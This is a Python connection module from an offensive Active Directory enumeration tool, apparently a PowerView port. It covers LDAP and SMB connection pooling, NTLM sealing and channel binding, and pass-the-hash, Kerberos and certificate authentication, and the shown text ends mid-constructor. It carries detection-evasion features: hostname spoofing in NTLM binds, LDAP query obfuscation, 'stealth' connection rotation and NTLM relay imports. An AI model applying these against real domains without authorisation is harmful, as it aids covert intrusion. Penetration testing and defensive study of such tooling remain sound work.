#!/usr/bin/env python3
from powerview.utils.session import session_lock, session_locked, share_session_lock
from impacket.smbconnection import SMBConnection, SessionError
from impacket.smb3structs import FILE_READ_DATA, FILE_WRITE_DATA
from impacket.dcerpc.v5 import samr, epm, transport, rpcrt, rprn, srvs, wkst, scmr, drsuapi
from impacket.dcerpc.v5.rpcrt import DCERPCException, RPC_C_AUTHN_WINNT, RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_AUTHN_GSS_NEGOTIATE
from impacket.dcerpc.v5.dtypes import NULL
from impacket.spnego import SPNEGO_NegTokenResp
from impacket.uuid import uuidtup_to_bin
# for relay used
from impacket.examples.ntlmrelayx.servers.httprelayserver import HTTPRelayServer
from impacket.examples.ntlmrelayx.clients.ldaprelayclient import LDAPRelayClient
from impacket.examples.ntlmrelayx.utils.config import NTLMRelayxConfig
from impacket.examples.ntlmrelayx.utils.targetsutils import TargetsProcessor
from impacket.ntlm import NTLMAuthChallenge, NTLMSSP_AV_FLAGS, AV_PAIRS, NTLMAuthNegotiate, NTLMSSP_NEGOTIATE_SIGN, NTLMSSP_NEGOTIATE_ALWAYS_SIGN, NTLMAuthChallengeResponse, NTLMSSP_NEGOTIATE_KEY_EXCH, NTLMSSP_NEGOTIATE_VERSION, NTLMSSP_NEGOTIATE_UNICODE
from impacket.nt_errors import STATUS_SUCCESS, STATUS_ACCESS_DENIED
from impacket.dcerpc.v5.dcomrt import DCOMConnection
from impacket.dcerpc.v5.dcom import wmi
from impacket.dcerpc.v5.dcom.wmi import DCERPCSessionError

from powerview.utils.helpers import (
	get_machine_name,
	host2ip,
	ip2host,
	is_valid_fqdn,
	dn2domain,
	is_ipaddress,
	get_principal_dc_address,
	get_system_nameserver,
	is_proxychains
)
from powerview.lib.resolver import (
	LDAP,
	TRUST,
	EXCHANGE
)
from powerview.utils.certificate import (
	load_pfx,
	key_to_pem,
	cert_to_pem
)
import random
import ssl
import threading
from collections import OrderedDict
from datetime import datetime, timezone
import time
import ldap3
import logging
import json
from struct import unpack
from binascii import unhexlify
import tempfile
import os
import socket

from ldap3.operation import bind
from ldap3.core.results import RESULT_SUCCESS, RESULT_STRONGER_AUTH_REQUIRED
import powerview.lib.adws as adws
from ldap3 import Connection as LDAP3Connection
from powerview.lib.adws.core.connection import Connection as ADWSConnection
from powerview.lib.krb5.gss import GSSError, accept_ap_rep
from powerview.lib.ldap3.filters import restore_filter_escape_decoding
from powerview.lib.ldap3.sasl import SaslSocket, install_ldap_protection
from powerview.lib.ldapx import attach as attach_obfuscation, detach as detach_obfuscation
from powerview.utils.obfuscation import ObfuscationSettings

restore_filter_escape_decoding()

_gethostname_lock = threading.Lock()
_original_gethostname = socket.gethostname

def _hide_local_hostname():
	# Process-wide and installed once. The NTLM bind reads the client name here; impacket SMB uses it only for the NetBIOS session name
	with _gethostname_lock:
		if socket.gethostname is _original_gethostname:
			socket.gethostname = lambda: "localhost"

class ConnectionSetupError(Exception):
	"""Raised when a connection cannot be established due to configuration or auth errors."""
	pass

CHANNEL_BINDING_ERROR = '80090346'

def tls_channel_binding_token(peer_certificate):
	from hashlib import md5
	from cryptography import x509
	from cryptography.hazmat.primitives import hashes

	try:
		algorithm = x509.load_der_x509_certificate(peer_certificate).signature_hash_algorithm
	except Exception:
		algorithm = None
	# RFC 5929 section 4.1
	if algorithm is None or isinstance(algorithm, (hashes.MD5, hashes.SHA1)):
		algorithm = hashes.SHA256()
	digest = hashes.Hash(algorithm)
	digest.update(peer_certificate)
	application_data = b'tls-server-end-point:' + digest.finalize()
	bindings = b'\x00' * 16 + len(application_data).to_bytes(4, 'little') + application_data
	return md5(bindings).digest()

WINDOWS_NTLM_VERSION = (10, 0, 26100)
WINDOWS_NTLM_NEGOTIATE_FLAGS = 0xe20882b7
LDAP_SASL_BUFFER_SIZE = 0x400000

class SpnegoNtlmSeal:
	def __init__(self, flags, session_key):
		from impacket import ntlm
		from Cryptodome.Cipher import ARC4
		self._flags = flags
		self._client_signing_key = ntlm.SIGNKEY(flags, session_key)
		self._server_signing_key = ntlm.SIGNKEY(flags, session_key, 'Server')
		self._client_handle = ARC4.new(ntlm.SEALKEY(flags, session_key)).encrypt
		self._server_handle = ARC4.new(ntlm.SEALKEY(flags, session_key, 'Server')).encrypt
		self._sequence = 0

	def seal(self, message):
		from impacket import ntlm
		sealed, signature = ntlm.SEAL(self._flags, self._client_signing_key, None, message, message, self._sequence, self._client_handle)
		self._sequence += 1
		return signature.getData() + sealed

	def unseal(self, message):
		from impacket import ntlm
		signature = message[:16]
		plain = self._server_handle(message[16:])
		expected = ntlm.MAC(self._flags, self._server_handle, self._server_signing_key, unpack('<i', signature[12:16])[0], plain).getData()
		if expected != signature:
			raise ldap3.core.exceptions.LDAPSignatureVerificationFailedError(f"Signature verification failed for a sealed LDAP message (expected {expected.hex()}, got {signature.hex()})")
		return plain

class ConnectionPoolEntry:
	"""Represents a single connection entry in the pool with metadata"""
	
	def __init__(self, connection, domain, created_time=None, *, owns_connection=True):
		self.connection = connection
		self.owns_connection = owns_connection
		self.domain = domain.lower()
		self.created_time = created_time or time.time()
		self.last_used = time.time()
		self.use_count = 0
		self.is_healthy = True
		self._lock = threading.RLock()
	
	def mark_used(self):
		"""Mark this connection as recently used"""
		with self._lock:
			self.last_used = time.time()
			self.use_count += 1

	def mark_failed(self):
		self.is_healthy = False
		if not self.owns_connection:
			session_lock(self.connection).interrupted = True
	
	def is_alive(self):
		lock = session_lock(self.connection)
		if not lock.acquire(blocking=False):
			return self.is_healthy
		try:
			if lock.interrupted:
				return self.is_healthy
			if not self.is_healthy:
				return False
			alive = self.connection.is_connection_alive()
			if not alive:
				self.mark_failed()
			return alive
		except Exception:
			self.mark_failed()
			return False
		finally:
			lock.release()

	def close(self):
		with self._lock:
			self.is_healthy = False
		if not self.owns_connection:
			return
		try:
			if hasattr(self.connection, 'close'):
				self.connection.close()
		except Exception as e:
			logging.debug(f"Error closing connection for {self.domain}: {str(e)}")

class ConnectionPool:
	"""
	Advanced connection pool for managing domain connections with:
	- Keep-alive mechanism to maintain connections (disabled by default, enabled when keepalive_interval is set)
	- Connection attempt rate limiting
	- LRU eviction policy
	- Thread-safe operations
	- Background maintenance (disabled by default, enabled when intervals are set)
	"""
	
	_pool_type = 'LDAP'

	def __init__(self, max_connections=10, cleanup_interval=0, keepalive_interval=0):
		if max_connections < 1 or cleanup_interval < 0 or keepalive_interval < 0:
			raise ValueError('Pool size must be positive and maintenance intervals must be nonnegative')
		self.max_connections = max_connections
		self.cleanup_interval = cleanup_interval
		self.keepalive_interval = keepalive_interval
		self._shutdown_in_progress = False

		self._pool = OrderedDict()
		self._pool_lock = threading.RLock()

		self._connection_attempts = {}
		self._attempts_lock = threading.Lock()
		self._max_connection_attempts = 3
		self._attempt_reset_time = 300
		
		self._cleanup_thread = None
		self._keepalive_thread = None
		self._shutdown_event = threading.Event()
		self._start_maintenance_threads()
	
	def _start_maintenance_threads(self):
		"""Start the background maintenance threads"""
		if self.cleanup_interval > 0 and (self._cleanup_thread is None or not self._cleanup_thread.is_alive()):
			self._cleanup_thread = threading.Thread(
				target=self._cleanup_worker,
				daemon=True,
				name="ConnectionPool-Cleanup"
			)
			self._cleanup_thread.start()
			logging.debug(f"[ConnectionPool] Started {self._pool_type} connection pool cleanup thread")
		
		if self.keepalive_interval > 0 and (self._keepalive_thread is None or not self._keepalive_thread.is_alive()):
			self._keepalive_thread = threading.Thread(
				target=self._keepalive_worker,
				daemon=True,
				name="ConnectionPool-KeepAlive"
			)
			self._keepalive_thread.start()
			logging.debug(f"[ConnectionPool] Started {self._pool_type} connection pool keep-alive thread")
	
	def _cleanup_worker(self):
		"""Background worker that periodically cleans up expired connections"""
		while not self._shutdown_event.wait(self.cleanup_interval):
			try:
				self._cleanup_expired_connections()
				self._reset_connection_attempts()
			except Exception as e:
				logging.debug(f"[ConnectionPool] Error in {self._pool_type} connection pool cleanup: {str(e)}")
	
	def _keepalive_worker(self):
		"""Background worker that periodically sends keep-alive to maintain connections"""
		while not self._shutdown_event.wait(self.keepalive_interval):
			try:
				self._perform_keepalive()
			except Exception as e:
				logging.debug(f"[ConnectionPool] Error in {self._pool_type} connection pool keep-alive: {str(e)}")
	
	def _perform_keepalive(self):
		"""Send keep-alive to all active connections to maintain them"""
		keepalive_domains = []
		dead_domains = []
		
		with self._pool_lock:
			for domain, entry in list(self._pool.items()):
				keepalive_domains.append((domain, entry))
		
		for domain, entry in keepalive_domains:
			lock = session_lock(entry.connection)
			if not lock.acquire(blocking=False):
				continue
			try:
				if lock.interrupted:
					continue
				if hasattr(entry.connection, 'keep_alive'):
					success = entry.connection.keep_alive()
					if success:
						entry.mark_used()
					else:
						entry.mark_failed()
						dead_domains.append((domain, entry))
						logging.debug(f"[ConnectionPool] {self._pool_type} connection keep-alive failed for domain: {domain}")
				else:
					if entry.is_alive():
						entry.mark_used()
					else:
						dead_domains.append((domain, entry))
						logging.debug(f"[ConnectionPool] {self._pool_type} connection dead during keep-alive for domain: {domain}")
			except Exception as e:
				entry.mark_failed()
				dead_domains.append((domain, entry))
				logging.debug(f"[ConnectionPool] {self._pool_type} keep-alive error for domain {domain}: {str(e)}")
			finally:
				lock.release()

		for domain, entry in dead_domains:
			self.remove_connection(domain, expected=entry)
	
	def _cleanup_expired_connections(self):
		"""Remove only truly dead connections from the pool"""
		# Snapshot entries under lock, check liveness outside
		candidates = []
		with self._pool_lock:
			for domain, entry in list(self._pool.items()):
				candidates.append((domain, entry))

		dead_domains = []
		for domain, entry in candidates:
			if not entry.is_alive():
				dead_domains.append((domain, entry))

		for domain, entry in dead_domains:
			self.remove_connection(domain, expected=entry)
	
	def _reset_connection_attempts(self):
		"""Reset connection attempt counters for domains after timeout"""
		current_time = time.time()
		domains_to_reset = []

		with self._attempts_lock:
			for domain, (attempts, last_attempt_time) in list(self._connection_attempts.items()):
				if (current_time - last_attempt_time) > self._attempt_reset_time:
					domains_to_reset.append(domain)

			for domain in domains_to_reset:
				if domain in self._connection_attempts:
					del self._connection_attempts[domain]
					logging.debug(f"[ConnectionPool] {self._pool_type} reset connection attempts for domain: {domain}")

	def _can_attempt_connection(self, domain):
		"""Check if we can attempt a connection to the domain (rate limiting)"""
		current_time = time.time()
		with self._attempts_lock:
			if domain in self._connection_attempts:
				attempts, last_attempt_time = self._connection_attempts[domain]
				if attempts >= self._max_connection_attempts and (current_time - last_attempt_time) < 60:
					return False
		return True

	def _record_connection_attempt(self, domain, success=False):
		"""Record a connection attempt (success or failure)"""
		current_time = time.time()
		with self._attempts_lock:
			if success:
				if domain in self._connection_attempts:
					del self._connection_attempts[domain]
			else:
				attempts, _ = self._connection_attempts.get(domain, (0, 0))
				self._connection_attempts[domain] = (attempts + 1, current_time)
	
	def get_connection(self, domain, connection_factory):
		domain = domain.lower()
		if not self._can_attempt_connection(domain):
			raise ConnectionError(f"Too many recent failed connection attempts to domain {domain}")
		with self._pool_lock:
			entry = self._pool.get(domain)
			if entry and entry.is_healthy:
				entry.mark_used()
				self._pool.move_to_end(domain)
				logging.debug(f"[ConnectionPool] {self._pool_type} Reusing connection for domain: {domain}")
				return entry.connection
		try:
			new_connection = connection_factory()
			if not new_connection.is_connection_alive():
				raise ConnectionError(f"Created connection for {domain} is not alive")
		except Exception as error:
			self._record_connection_attempt(domain, success=False)
			logging.warning(f"Failed to create connection for domain {domain}: {error}")
			raise

		discarded = []
		with self._pool_lock:
			existing = self._pool.get(domain)
			if existing and existing.is_healthy:
				existing.mark_used()
				self._pool.move_to_end(domain)
				selected = existing.connection
				logging.debug(f"[ConnectionPool] {self._pool_type} Reusing connection for domain: {domain}")
				discarded.append(ConnectionPoolEntry(new_connection, domain))
			else:
				if existing:
					discarded.append(self._pool.pop(domain))
				if len(self._pool) >= self.max_connections:
					discarded.append(self._pool.popitem(last=False)[1])
					logging.debug(f"[ConnectionPool] {self._pool_type} Evicting connection for domain: {discarded[-1].domain}")
				entry = ConnectionPoolEntry(new_connection, domain)
				entry.mark_used()
				self._pool[domain] = entry
				selected = new_connection
				logging.debug(f"[ConnectionPool] {self._pool_type} Added connection for domain: {domain}")
		for entry in discarded:
			entry.close()
		self._record_connection_attempt(domain, success=True)
		return selected

	def entries(self) -> list[ConnectionPoolEntry]:
		with self._pool_lock:
			return list(self._pool.values())

	def add_connection(self, connection, domain, *, owns_connection=True):
		domain = domain.lower()
		if not connection.is_connection_alive():
			raise ConnectionError(f"Cannot add dead connection for domain {domain}")
		discarded = []
		with self._pool_lock:
			existing = self._pool.get(domain)
			if existing and existing.connection is connection and existing.is_healthy:
				existing.owns_connection = owns_connection
				existing.mark_used()
				self._pool.move_to_end(domain)
				return
			if existing:
				self._pool.pop(domain)
				if existing.connection is not connection:
					discarded.append(existing)
			if len(self._pool) >= self.max_connections:
				discarded.append(self._pool.popitem(last=False)[1])
				logging.debug(f"[ConnectionPool] {self._pool_type} Evicting connection for domain: {discarded[-1].domain}")
			self._pool[domain] = ConnectionPoolEntry(connection, domain, owns_connection=owns_connection)
			logging.debug(f"[ConnectionPool] {self._pool_type} Added connection for domain: {domain}")
		for entry in discarded:
			entry.close()

	def remove_connection(self, domain, expected=None):
		with self._pool_lock:
			if expected is not None and self._pool.get(domain.lower()) is not expected:
				return
			entry = self._pool.pop(domain.lower(), None)
		if entry:
			entry.close()
			logging.debug(f"[ConnectionPool] {self._pool_type} Removed connection for domain: {entry.domain}")

	def get_all_domains(self):
		"""Get list of all domains with active connections"""
		with self._pool_lock:
			return list(self._pool.keys())
	
	def get_pool_stats(self):
		"""Get detailed statistics about the connection pool"""
		with self._pool_lock:
			snapshot = list(self._pool.items())
			with self._attempts_lock:
				failed_attempts = len(self._connection_attempts)
			stats = {
				'total_connections': len(snapshot),
				'max_connections': self.max_connections,
				'failed_attempts': failed_attempts,
				'domains': {}
			}

		# Check liveness outside pool lock
		for domain, entry in snapshot:
			stats['domains'][domain] = {
				'last_used': entry.last_used,
				'use_count': entry.use_count,
				'age': time.time() - entry.created_time,
				'is_alive': entry.is_healthy
			}

		return stats
	
	def health_check(self):
		"""Perform a health check on all connections and remove dead ones"""
		# Snapshot entries under lock, check liveness outside
		candidates = []
		with self._pool_lock:
			for domain, entry in list(self._pool.items()):
				candidates.append((domain, entry))

		dead_domains = []
		for domain, entry in candidates:
			if not entry.is_alive():
				dead_domains.append((domain, entry))

		for domain, entry in dead_domains:
			self.remove_connection(domain, expected=entry)

		return len(dead_domains)
	
	def shutdown(self):
		"""Shutdown the connection pool and cleanup all resources"""
		if self._shutdown_in_progress:
			return  # Prevent recursive shutdown
		
		self._shutdown_in_progress = True
		logging.debug(f"[ConnectionPool] {self._pool_type} shutting down connection pool...")
		
		try:
			self._shutdown_event.set()
			
			# Only join cleanup thread if it was started
			if hasattr(self, '_cleanup_thread') and self._cleanup_thread and self._cleanup_thread is not threading.current_thread() and self._cleanup_thread.is_alive():
				self._cleanup_thread.join(timeout=5)
			
			# Only join keepalive thread if it was started
			if hasattr(self, '_keepalive_thread') and self._keepalive_thread and self._keepalive_thread is not threading.current_thread() and self._keepalive_thread.is_alive():
				self._keepalive_thread.join(timeout=5)
			
			with self._pool_lock:
				entries = list(self._pool.values())
				self._pool.clear()
			for entry in entries:
				entry.close()

			logging.debug(f"[ConnectionPool] {self._pool_type} connection pool shutdown complete")
		except Exception as e:
			logging.debug(f"[ConnectionPool] {self._pool_type} error during connection pool shutdown: {str(e)}")
	
	def __del__(self):
		if hasattr(self, '_shutdown_in_progress') and self._shutdown_in_progress:
			return  # Prevent recursive shutdown
		
		try:
			self.shutdown()
		except Exception:
			pass

class SMBConnectionEntry(ConnectionPoolEntry):
	"""Represents a single SMB connection entry in the pool with metadata"""
	
	def __init__(self, connection, host, created_time=None):
		super().__init__(connection, host, created_time)
		self.host = host
		self.last_check_time = time.time()
	
	def is_alive(self, force_check=False):
		"""Check if the underlying SMB connection is still alive"""
		with self._lock:
			if not self.is_healthy:
				return False
			current_time = time.time()
			if force_check or (current_time - self.last_check_time > 60):
				try:
					self.connection._SMBConnection.echo()
					self.last_check_time = current_time
					return True
				except Exception as e:
					self.is_healthy = False
					return False
			return True
	
	def close(self):
		"""Close the underlying SMB connection"""
		with self._lock:
			self.is_healthy = False
			try:
				if hasattr(self.connection, 'close'):
					self.connection.close()
			except Exception as e:
				logging.debug(f"[SMBConnectionPool] error closing SMB connection for {self.host}: {str(e)}")

class SMBConnectionPool(ConnectionPool):
	"""
	Specialized connection pool for managing SMB connections with:
	- SMB-specific health checking via listShares()
	- Enhanced keep-alive mechanism for SMB sessions
	- Port fallback support (445 -> 139)
	- Connection rotation for stealth operations
	"""
	
	_pool_type = 'SMB'

	def __init__(self, max_connections=20, cleanup_interval=400, keepalive_interval=300):
		super().__init__(max_connections, cleanup_interval, keepalive_interval)
	
	def _perform_keepalive(self):
		"""Send keep-alive to all active SMB connections to maintain them"""
		keepalive_hosts = []
		dead_hosts = []
		
		with self._pool_lock:
			for host, entry in list(self._pool.items()):
				keepalive_hosts.append((host, entry))
		
		for host, entry in keepalive_hosts:
			try:
				if entry.is_alive(force_check=True):
					entry.mark_used()
					# logging.debug(f"SMB connection alive for host: {host}")
				else:
					dead_hosts.append(host)
					logging.debug(f"[SMBConnectionPool] {self._pool_type} SMB connection dead during keep-alive for host: {host}")
			except Exception as e:
				dead_hosts.append(host)
				logging.debug(f"[SMBConnectionPool] {self._pool_type} SMB keep-alive error for host {host}: {str(e)}")
		
		if dead_hosts:
			with self._pool_lock:
				for host in dead_hosts:
					if host in self._pool:
						entry = self._pool.pop(host)
						entry.close()
						logging.debug(f"[SMBConnectionPool] {self._pool_type} removed dead SMB connection for host: {host}")
	
	def get_connection(self, host, connection_factory, show_exceptions=True):
		"""
		Get an SMB connection for the specified host, creating one if necessary

		Args:
			host (str): Target host name or IP
			connection_factory (callable): Function to create new SMB connections

		Returns:
			SMBConnection object for the host

		Raises:
			ConnectionError: If connection cannot be established or rate limited
		"""
		host = host.lower()

		if not self._can_attempt_connection(host):
			raise ConnectionError(f"Too many recent failed SMB connection attempts to host {host}")

		# Check for existing live connection (lock held briefly, no I/O)
		with self._pool_lock:
			if host in self._pool:
				entry = self._pool[host]
				if entry.is_healthy:
					entry.mark_used()
					self._pool.move_to_end(host)
					logging.debug(f"[SMBConnectionPool] {self._pool_type} reusing existing SMB connection for host: {host}")
					return entry.connection
				else:
					entry.close()
					del self._pool[host]
					logging.debug(f"[SMBConnectionPool] {self._pool_type} removed dead SMB connection for host: {host}")

		# Factory call outside the lock — may block on TCP connect/auth
		try:
			new_connection = connection_factory()
		except Exception as e:
			self._record_connection_attempt(host, success=False)
			if show_exceptions:
				logging.error(f"Failed to create SMB connection for host {host}: {str(e)}")
				raise
			return None

		# Re-acquire lock to insert the new connection
		with self._pool_lock:
			if host in self._pool:
				existing = self._pool[host]
				if existing.is_healthy:
					existing.mark_used()
					self._pool.move_to_end(host)
					logging.debug(f"[SMBConnectionPool] {self._pool_type} discarding duplicate SMB connection for host: {host}")
					try:
						if hasattr(new_connection, 'close'):
							new_connection.close()
					except Exception:
						pass
					return existing.connection
				else:
					existing.close()
					del self._pool[host]

			if len(self._pool) >= self.max_connections:
				oldest_host, oldest_entry = self._pool.popitem(last=False)
				oldest_entry.close()
				logging.debug(f"[SMBConnectionPool] {self._pool_type} evicted oldest SMB connection for host: {oldest_host}")

			entry = SMBConnectionEntry(new_connection, host)
			entry.mark_used()
			self._pool[host] = entry
			self._record_connection_attempt(host, success=True)

			logging.debug(f"[SMBConnectionPool] {self._pool_type} created new SMB connection for host: {host}")
			return new_connection
	
	def add_connection(self, connection, host):
		"""Add an SMB connection to the pool with proper validation and management"""
		host = host.lower()
		
		with self._pool_lock:
			if host in self._pool:
				old_entry = self._pool[host]
				old_entry.close()
				logging.debug(f"[SMBConnectionPool] {self._pool_type} replaced existing SMB connection for host: {host}")
			
			if len(self._pool) >= self.max_connections and host not in self._pool:
				oldest_host, oldest_entry = self._pool.popitem(last=False)
				oldest_entry.close()
				logging.debug(f"[SMBConnectionPool] {self._pool_type} evicted oldest SMB connection for host: {oldest_host}")
			
			self._pool[host] = SMBConnectionEntry(connection, host)
			logging.debug(f"[SMBConnectionPool] {self._pool_type} added SMB connection for host: {host}")

	def remove_connection(self, host):
		"""Remove an SMB connection from the pool with proper cleanup"""
		host = host.lower()
		with self._pool_lock:
			if host in self._pool:
				entry = self._pool.pop(host)
				entry.close()
				logging.debug(f"[SMBConnectionPool] {self._pool_type} removed SMB connection for host: {host}")
			else:
				logging.debug(f"[SMBConnectionPool] {self._pool_type} no SMB connection found for host: {host}")
	
	def get_all_hosts(self):
		"""Get list of all hosts with active SMB connections"""
		with self._pool_lock:
			return list(self._pool.keys())
	
	def get_pool_stats(self):
		"""Get detailed statistics about the SMB connection pool"""
		with self._pool_lock:
			snapshot = list(self._pool.items())
			with self._attempts_lock:
				failed_attempts = len(self._connection_attempts)
			stats = {
				'protocol': 'SMB',
				'total_connections': len(snapshot),
				'max_connections': self.max_connections,
				'failed_attempts': failed_attempts,
				'hosts': {}
			}

		for host, entry in snapshot:
			stats['hosts'][host] = {
				'last_used': entry.last_used,
				'use_count': entry.use_count,
				'age': time.time() - entry.created_time,
				'is_alive': entry.is_healthy,
				'last_check_time': entry.last_check_time
			}

		return stats

def apply_obfuscation(session, settings: ObfuscationSettings | None) -> None:
	if isinstance(session, LDAP3Connection):
		if settings is None:
			detach_obfuscation(session)
		else:
			attach_obfuscation(session, settings.obfuscator, settings.operations)
	elif isinstance(session, ADWSConnection):
		searches = settings is not None and "search" in settings.operations
		session.obfuscator = settings.obfuscator if searches else None


class CONNECTION:
	obfuscation = None

	@property
	def ldap_session(self):
		lock = session_lock(self)
		with lock:
			if lock.interrupted and not lock.recovering:
				if not lock.owner.reset_connection(fresh=True):
					raise ConnectionError('LDAP session interrupted; relay again' if getattr(lock.owner, '_relayed_session', False) else 'LDAP session recovery failed')
			return getattr(lock.owner or self, '_ldap_session', None)

	@ldap_session.setter
	def ldap_session(self, value):
		if value is not None:
			previous = getattr(self, '_ldap_session', None)
			if previous is not None and '_powerview_query_cache' in vars(previous):
				value._powerview_query_cache = previous._powerview_query_cache
			share_session_lock(self, value)
			apply_obfuscation(value, self.obfuscation)
		self._ldap_session = value

	def _new_ldap3_connection(self, *args, auto_bind: str = ldap3.AUTO_BIND_NONE, **kwargs) -> ldap3.Connection:
		connection = ldap3.Connection(*args, **kwargs)
		apply_obfuscation(connection, self.obfuscation)
		# Bind only once the interceptor is attached, so the bind-time RootDSE and schema reads are obfuscated too.
		if auto_bind != ldap3.AUTO_BIND_NONE:
			connection.auto_bind = auto_bind
			connection._do_auto_bind()
		return connection

	def set_obfuscation(self, settings: ObfuscationSettings | None) -> None:
		pending, seen = [self], set()
		while pending:
			connection = pending.pop()
			if id(connection) in seen:
				continue
			seen.add(id(connection))
			connection.obfuscation = settings
			session = getattr(connection, '_ldap_session', None)
			if session is not None:
				apply_obfuscation(session, settings)
			pending.extend(entry.connection for entry in connection._connection_pool.entries())

	@staticmethod
	def _get_formatter():
		return {
			"sAMAccountType": LDAP.resolve_samaccounttype,
			"lastLogon": LDAP.ldap2datetime,
			"whenCreated": LDAP.resolve_generalized_time,
			"whenChanged": LDAP.resolve_generalized_time,
			"pwdLastSet": LDAP.ldap2datetime,
			"badPasswordTime": LDAP.ldap2datetime,
			"lastLogonTimestamp": LDAP.ldap2datetime,
			"objectGUID": LDAP.bin_to_guid,
			"objectSid": LDAP.bin_to_sid,
			"securityIdentifier": LDAP.bin_to_sid,
			"mS-DS-CreatorSID": LDAP.bin_to_sid,
			"ms-Mcs-AdmPwdExpirationTime": LDAP.ldap2datetime,
			"msLAPS-PasswordExpirationTime": LDAP.ldap2datetime,
			"msDS-ManagedPassword": LDAP.formatGMSApass,
			"msDS-GroupMSAMembership": LDAP.parseMSAMembership,
			"pwdProperties": LDAP.resolve_pwdProperties,
			"userAccountControl": LDAP.resolve_uac,
			"msDS-SupportedEncryptionTypes": LDAP.resolve_enc_type,
			"trustAttributes": TRUST.resolve_trustAttributes,
			"trustType": TRUST.resolve_trustType,
			"trustDirection": TRUST.resolve_trustDirection,
			"msExchVersion": EXCHANGE.resolve_msExchVersion,
			"msDS-AllowedToActOnBehalfOfOtherIdentity": LDAP.resolve_msDSAllowedToActOnBehalfOfOtherIdentity,
			"msDS-TrustForestTrustInfo": LDAP.resolve_msDSTrustForestTrustInfo,
			"pKIExpirationPeriod": LDAP.resolve_pKIExpirationPeriod,
			"pKIOverlapPeriod": LDAP.resolve_pKIOverlapPeriod,
			"msDS-DelegatedMSAState": LDAP.resolve_delegated_msa_state
		}

	def _resolve_protocol(self, tls):
		"""Resolve protocol name, SSL flag, and port based on current protocol settings and TLS context.

		Returns:
			tuple: (proto_name, use_ssl, port)
		"""
		if tls:
			if self.use_ldaps:
				return "LDAPS", True, self.port or 636
			elif self.use_gc_ldaps:
				return "GCssl", True, self.port or 3269
		else:
			if self.use_gc:
				return "GC", False, self.port or 3268
			elif self.use_ldap:
				return "LDAP", False, self.port or 389
		return None, None, None

	@staticmethod
	def _ldaps_tls(legacy=False):
		if legacy:
			return ldap3.Tls(validate=ssl.CERT_NONE, version=ssl.PROTOCOL_TLSv1, ciphers='ALL:@SECLEVEL=0')
		return ldap3.Tls(validate=ssl.CERT_NONE, version=ssl.PROTOCOL_TLS_CLIENT)

	def _wants_channel_binding(self, use_ssl, channel_binding=None):
		if channel_binding is None:
			channel_binding = getattr(self, 'channel_binding', True)
		return bool(use_ssl and channel_binding and getattr(self, 'channel_binding_supported', False))

	def _wants_sign_and_seal(self, use_ssl, sign_and_seal=None):
		if sign_and_seal is None:
			sign_and_seal = getattr(self, 'sign_and_seal', True)
		return bool(not use_ssl and sign_and_seal and getattr(self, 'sign_and_seal_supported', False))

	def _security_kwargs(self, use_ssl, auth_method, sasl_mechanism=None, sign_and_seal=None, channel_binding=None):
		ntlm = auth_method == ldap3.NTLM
		gssapi = auth_method == ldap3.SASL and sasl_mechanism == ldap3.KERBEROS
		# ldap3 only accepts channel_binding for NTLM; GSSAPI binds the TLS channel itself
		if ntlm and self._wants_channel_binding(use_ssl, channel_binding):
			return {"channel_binding": ldap3.TLS_CHANNEL_BINDING}
		if (ntlm or gssapi) and self._wants_sign_and_seal(use_ssl, sign_and_seal):
			return {"session_security": ldap3.ENCRYPT}
		return {}

	def _set_session_security_state(self, session=None, channel_binding=False):
		self.sign_and_seal_active = (isinstance(getattr(session, 'socket', None), SaslSocket)
			or getattr(session, 'session_security', None) == getattr(ldap3, 'ENCRYPT', object()))
		self.channel_binding_active = bool(channel_binding)

	def _signing_required_error(self, auth_method):
		if auth_method == ldap3.SIMPLE:
			return "LDAP signing is enforced and SIMPLE binds over plain LDAP cannot be signed. Use LDAPS or NTLM/Kerberos"
		if not getattr(self, 'sign_and_seal', True):
			return "LDAP signing is enforced by the server. Remove --no-sign-and-seal or use LDAPS"
		if not getattr(self, 'sign_and_seal_supported', False):
			return "LDAP signing is enforced but the installed ldap3 does not support sign and seal. Use LDAPS"
		return "LDAP signing is enforced by the server"

	def _channel_binding_required_error(self):
		if not getattr(self, 'channel_binding', True):
			return "LDAP channel binding is enforced by the server. Remove --no-channel-binding"
		if not getattr(self, 'channel_binding_supported', False):
			return "LDAP channel binding is enforced but the installed ldap3 does not support channel binding"
		return "LDAP channel binding is enforced and the server rejected the channel binding token"

	def __init__(self, args, _is_child=False):
		session_lock(self)
		self.args = args
		self._connection_pool = ConnectionPool(
			max_connections=getattr(args, 'max_connections', 10),
			cleanup_interval=getattr(args, 'pool_cleanup_interval', 0),
			keepalive_interval=0 if _is_child or getattr(args, 'query', None) else getattr(args, 'keepalive_interval', 0)
		)
		# Child connections (cross-domain) don't need SMB pool maintenance threads
		self._smb_pool = SMBConnectionPool(
			max_connections=20,
			cleanup_interval=0 if _is_child or getattr(args, 'query', None) else 400,
			keepalive_interval=0 if _is_child or getattr(args, 'query', None) else getattr(args, 'keepalive_interval', 0)
		)

		self._current_domain = None
		self.username = args.username
		self.password = args.password
		self.domain = args.domain
		self.auth_domain = args.domain  # self.domain follows the DC's naming context after bind
		self.lmhash = args.lmhash
		self.nthash = args.nthash
		self.use_kerberos = args.use_kerberos
		self.use_simple_auth = args.use_simple_auth
		self.use_ldap = args.use_ldap
		self.use_ldaps = args.use_ldaps
		self.use_gc = args.use_gc
		self.use_gc_ldaps = args.use_gc_ldaps
		self.use_adws = args.use_adws
		self.proto = None
		self.port = args.port
		self.hashes = args.hashes
		self.auth_aes_key = args.auth_aes_key
		if self.auth_aes_key is not None and self.use_kerberos is False:
			self.use_kerberos = True
		self.no_pass = args.no_pass
		if args.nameserver is None and is_ipaddress(args.ldap_address) and not is_proxychains():
			logging.debug(f"Using {args.ldap_address} as nameserver")
			self.nameserver = args.ldap_address
		elif args.nameserver and is_ipaddress(args.nameserver):
			self.nameserver = args.nameserver
		else:
			self.nameserver = None
		self.use_system_ns = args.use_system_ns
		self.stack_trace = args.stack_trace
		self.ldap_user_dn = args.ldap_user_dn

		self.pfx = args.pfx
		self.pfx_pass = None
		self.do_certificate = True if self.pfx is not None else False

		if self.pfx:
			try:
				with open(self.pfx, "rb") as f:
					pfx = f.read()
			except FileNotFoundError as e:
				logging.error(str(e))
				raise ConnectionSetupError(str(e))

			try:
				logging.debug("Loading certificate without password")
				self.key, self.cert = load_pfx(pfx)
			except ValueError as e:
				if "Invalid password or PKCS12 data" in str(e):
					logging.warning("Certificate requires password. Supply password")
					from getpass import getpass
					self.pfx_pass = getpass("Password:").encode()
					self.key, self.cert = load_pfx(pfx, self.pfx_pass)
			except Exception as e:
				logging.error(f"Unknown error: {str(e)}")
